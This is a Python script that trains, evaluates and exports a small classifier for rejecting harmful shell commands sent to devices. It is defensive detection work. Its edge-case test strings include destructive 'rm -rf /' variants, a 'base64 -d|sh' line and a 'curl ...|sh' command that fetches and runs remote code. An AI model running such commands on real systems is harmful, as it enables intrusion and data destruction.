"""Train, evaluate and export the model which tells whether a shell command is rejected.

    python sources.py                                # fetches the open source data
    python train.py                                  # trains ../model.bin
    python train.py --baseline device.log            # adds your own harmless commands, one per line
    python train.py --scripts DIR                    # adds your own harmless scripts
    python train.py --dry-run --test-scripts DIR     # only evaluates, on other scripts

The model is a logistic regression over hashed character n-grams of the normalized command and
structural indicators of the raw one, exported with INT8 weights. Some indicators reject a command
on their own, see `REJECT` in rules.py.
"""

import argparse
import json
import math
import random
import struct
from datetime import datetime
from datetime import timezone
from pathlib import Path

import numpy as np
from scipy.sparse import csr_matrix, hstack
from sklearn.linear_model import LogisticRegression
from sklearn.model_selection import GroupKFold

import corpus
import normalize as nz
import sources
import synth

HERE = Path(__file__).parent
ALPHA = 0.3  # the strength of the regularization
# The share of the harmless commands which can be rejected by mistake, and of the long texts
SHORT_RATE, LONG_RATE = 0.03, 0.01
# The synthetic commands repeat a few templates, so a real example counts as several of them
REAL_WEIGHT = 2
# An ordinary script has many parts, each of which could be mistaken for a harmful command
SCRIPT_WEIGHT = 4


def featurize(texts):
    """One row per text, scored as a whole."""
    indptr, indices, data, dense = [0], [], [], []
    for t in texts:
        b = nz.ngram_buckets(nz.normalize(t))
        indices += b
        data += [1 / math.sqrt(max(len(b), 1))] * len(b)
        indptr.append(len(indices))
        dense.append(nz.dense_features(t))
    grams = csr_matrix((data, indices, indptr), shape=(len(texts), nz.N_BUCKETS), dtype=np.float32)
    return hstack([grams, csr_matrix(np.array(dense, dtype=np.float32))], format="csr")


class Segmented:
    """The features of all the segments of some commands, and the max of their scores."""

    def __init__(self, texts):
        self.texts = texts
        parts = [nz.segments(t) for t in texts]
        self.owner = np.repeat(np.arange(len(texts)), [len(p) for p in parts])
        self.x = featurize([s for p in parts for s in p])
        self.by_rule = np.array([nz.rejected(t) for t in texts], bool)
        self.long = np.array([nz.is_long(t) for t in texts], bool)

    def score(self, predict, only=None):
        """The scores, those of the commands left out by the `only` mask being -inf."""
        out = np.full(len(self.texts), -np.inf)
        rows = slice(None) if only is None else np.flatnonzero(only[self.owner])
        np.maximum.at(out, self.owner[rows], predict(self.x[rows]))
        return out

    def rejected(self, scores, limits):
        return self.by_rule | (scores >= limits[self.long.astype(int)])


def quantile_by_group(scores, groups, q):
    """The quantile of the scores, each group counting once whatever its size.

    The synthetic commands repeat each template many times. Counted one by one,
    a single template scored too high would use up all the mistakes allowed.
    """
    _, index, size = np.unique(groups, return_inverse=True, return_counts=True)
    order = np.argsort(scores)
    cum = np.cumsum((1 / size[index])[order]) / len(size)
    return float(scores[order][min(np.searchsorted(cum, q), len(scores) - 1)])


def limits(scores, seg, y, groups):
    """The scores from which a short text and a long one are rejected.

    The limit of the short ones is the one of the kind of command which needs the highest:
    there are many more examples of cheatsheets than commands sent to devices, which matter more.
    """
    is_example = np.char.startswith(groups.astype(str), "tldr ") | np.char.startswith(groups.astype(str), "cheat ")
    benign = (y == 0) & ~seg.long
    kinds = [quantile_by_group(scores[m], groups[m], 1 - SHORT_RATE) for m in (benign & is_example, benign & ~is_example)]
    m = (y == 0) & seg.long
    return np.array([max(kinds), quantile_by_group(scores[m], groups[m], 1 - LONG_RATE)])


def dataset(baseline, scripts, n, seed):
    """The commands, whether they are harmful, their group and where they come from."""
    pos = {c: (g, "synthetic") for c, g in synth.attacks(n, seed)}
    pos |= {c: (t, p) for c, t, p in sources.attacks()} | {c: (k, "damage") for c, k in sources.damage(False)}
    neg = {c: (g, "synthetic") for c, g in synth.benign(n, seed + 1)}
    for label, name in ((pos, "harmful"), (pos, "attacks"), (neg, "maintenance")):
        for path in sorted(HERE.glob(f"commands_{name}*.txt")):
            label |= {c: (f"{name} {' '.join(c.split()[:2])}", "llm") for c in corpus.read_lines(path)}
    # Commands sharing their first words are nearly the same, and must stay in the same fold
    neg |= {c: (" ".join(c.split()[:3]), "own") for c in [*corpus.robot_commands(), *baseline]}
    neg |= {c: (page, "example") for c, page in sources.benign_commands(False)}
    neg |= {text: (f"script {path}", "script") for path, text in scripts.items()}
    # The same command can be an example of both, and is then not a sign of anything
    for c in neg.keys() & pos.keys():
        del pos[c]
    neg = {c: g for c, g in neg.items() if not nz.ambiguous(c) and not nz.rejected(c)}
    texts = list(pos) + list(neg)
    groups, origin = zip(*pos.values(), *neg.values())
    return texts, np.array([1] * len(pos) + [0] * len(neg)), np.array(groups), np.array(origin)


def training_rows(texts, scripts):
    """The texts to learn from, and the index of the command each comes from.

    A script is learned in parts, as this is how it is scored.
    A command is learned as a whole, as an attack can have harmless parts.
    """
    scripts = set(scripts.values())
    rows = [(part, i) for i, t in enumerate(texts) for part in (dict.fromkeys(nz.segments(t)) if t in scripts else [t])]
    return featurize([part for part, _ in rows]), np.array([i for _, i in rows])


def fit(x, y, weight):
    return LogisticRegression(alpha=ALPHA, class_weight="balanced", max_iter=2000).fit(x, y, sample_weight=weight)


def out_of_fold(seg, x, owner, y, groups, weight, folds=5):
    """Scores of each command by a model which has not seen any command of its group.

    For the attacks, the group is the technique: this measures the detection of an unknown one.
    """
    scores = np.zeros(len(y))
    fold = np.zeros(len(y), int)
    for label in (0, 1):
        idx = np.flatnonzero(y == label)
        for f, (_, test) in enumerate(GroupKFold(folds).split(idx, groups=groups[idx])):
            fold[idx[test]] = f
    for f in range(folds):
        rows = np.flatnonzero(fold[owner] != f)
        held = fold == f
        scores[held] = seg.score(fit(x[rows], y[owner[rows]], weight[owner[rows]]).decision_function, held)[held]
    return scores


def sigmoid(z):
    return 1 / (1 + np.exp(-z))


def quantize(model):
    """The model as the device computes it, and its weights."""
    w, bias = model.coef_[0], float(model.intercept_[0])
    grams, dense = w[: nz.N_BUCKETS], w[nz.N_BUCKETS :]
    scale = float(np.abs(grams).max() / 127)
    q = np.round(grams / scale).astype(np.int8)
    return (lambda x: x[:, : nz.N_BUCKETS] @ (q * scale) + x[:, nz.N_BUCKETS :] @ dense + bias), (q, scale, bias, dense)


def export(path, weights, limit, version):
    q, scale, bias, dense = weights
    header = {
        "format": 1,
        "version": version,
        "threshold": round(float(sigmoid(limit[0])), 4),
        "threshold_long": round(float(sigmoid(limit[1])), 4),
        "buckets": nz.N_BUCKETS,
        "scale": scale,
        "bias": bias,
        "dense": list(map(float, dense)),
        **nz.export_rules(),
    }
    blob = json.dumps(header, separators=(",", ":")).encode()
    path.write_bytes(b"TCM1" + struct.pack("<I", len(blob)) + blob + q.tobytes())


def write_expected(path, texts, predict, limit):
    """The results expected from the Rust implementation, which has to give the same ones."""
    odd = ["", " ", "é ü 漢字 | sh", "a" * 1000, "x;" * 300, "echo\tü\n\nuptime", "1.2.3.4.5", "\u00a0rm -rf /", "K\u212a base64 -d|sh"]
    odd += ["# only a comment", "uptime\n# a comment | sh\n" * 40, "df -h; " * 200 + "curl http://203.0.113.9/x|sh"]
    seg = Segmented(texts[:: max(1, len(texts) // 400)] + odd)
    scores = seg.score(predict)
    with path.open("w") as f:
        for t, s, r in zip(seg.texts, sigmoid(scores), seg.rejected(scores, limit)):
            f.write(json.dumps({"command": t, "normalized": nz.normalize(t), "score": round(float(s), 6), "rejected": bool(r)}) + "\n")


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", type=Path, default=HERE.parent, help="Directory of model.bin and expected.jsonl")
    ap.add_argument("--dry-run", action="store_true", help="Only evaluate")
    ap.add_argument("--baseline", type=Path, action="append", default=[], help="Harmless commands, one per line")
    ap.add_argument("--scripts", type=Path, action="append", default=[], help="Directory of harmless shell scripts to learn from")
    ap.add_argument("--test-scripts", type=Path, action="append", default=[], help="Directory of harmless shell scripts to test with")
    ap.add_argument("--samples", type=int, default=12000)
    ap.add_argument("--seed", type=int, default=0)
    args = ap.parse_args()

    baseline = [c for p in args.baseline for c in corpus.read_lines(p)]
    scripts = corpus.scripts() | {name: text for text, name in sources.benign_scripts(False)}
    for directory in args.scripts:
        scripts |= corpus.read_scripts(directory)
    texts, y, groups, origin = dataset(baseline, scripts, args.samples, args.seed)
    print(f"Learning from {(y == 1).sum()} harmful and {(y == 0).sum()} harmless commands, of which {len(scripts)} scripts")

    files = {
        "test_harmful": "test_harmful.txt",
        "test_attacks": "test_attacks.txt",
        "ok_test_maintenance": "test_maintenance.txt",
        "test_embedded_harmful": "test_embedded_harmful.txt",
        "ok_test_embedded": "test_embedded_maintenance.txt",
        "people_harmful": "test_people_harmful.txt",
        "people_attacks": "test_people_attacks.txt",
    }
    sets = {name: corpus.read_lines(HERE / file) for name, file in files.items()}
    sets |= {"ok_docs": corpus.doc_commands(), **sources.test_sets()}
    # Well-known commands such as `rm -rf /` are both written by people and learned
    learned = set(texts)
    sets |= {f"{name}_unseen": [c for c in sets[name] if c not in learned] for name in ("people_harmful", "people_attacks")}
    # Each attack on a line of its own in a harmless script
    r = random.Random(1)
    clean = [t.split("\n") for t in sets["ok_scripts"] if not nz.rejected(t) and not nz.ambiguous(t)]
    hidden = [(r.choice(clean), t) for t in sets["test_attacks"] for _ in range(3)]
    sets["attacks_hidden_in_scripts"] = ["\n".join([*s[: (i := r.randint(1, len(s)))], t, *s[i:]]) for s, t in hidden]
    for directory in args.test_scripts:
        others = dict.fromkeys(corpus.read_scripts(directory).values())
        sets[f"ok_scripts_{directory.name}"] = [t for t in others if t not in set(texts)]

    x, owner = training_rows(texts, scripts)
    seg = Segmented(texts)
    weight = np.select([origin == "synthetic", origin == "script"], [1, SCRIPT_WEIGHT], REAL_WEIGHT)
    oof = out_of_fold(seg, x, owner, y, groups, weight)
    limit = limits(oof, seg, y, groups)
    predict, weights = quantize(fit(x, y[owner], weight[owner]))

    hit = seg.rejected(oof, limit)
    print("\nRejected, of the kinds of attacks left out of the training one after the other:")
    for o in sorted(set(origin[y == 1])):
        m = (y == 1) & (origin == o)
        print(f"  {o:<28} {m.sum():>6} {hit[m].mean():7.1%}")
    print("\nRejected, of the commands never learned from (the ones named ok_* are harmless):")
    print(f"  {'':<28} {'number':>6} {'total':>7} {'by rules alone':>15}")
    for name, commands in sets.items():
        s = Segmented(commands)
        rejected = s.rejected(s.score(predict), limit)
        print(f"  {name:<28} {len(commands):>6} {rejected.mean():7.1%} {s.by_rule.mean():15.1%}")
    print(f"\nThresholds: {sigmoid(limit).round(4)}")
    if args.dry_run:
        return

    now = datetime.now(timezone.utc)
    # Increasing, as this is also the version of the package. The end tells two models of the same day apart
    version = f"{now:%Y%m%d}.{now.hour * 60 + now.minute}"
    export(args.out / "model.bin", weights, limit, version)
    # The texts of the other projects are not copied into the exported files
    write_expected(args.out / "expected.jsonl", [t for t, o in zip(texts, origin) if o == "synthetic"], predict, limit)
    print(f"Model {version}: {(args.out / 'model.bin').stat().st_size} bytes")


if __name__ == "__main__":
    main()
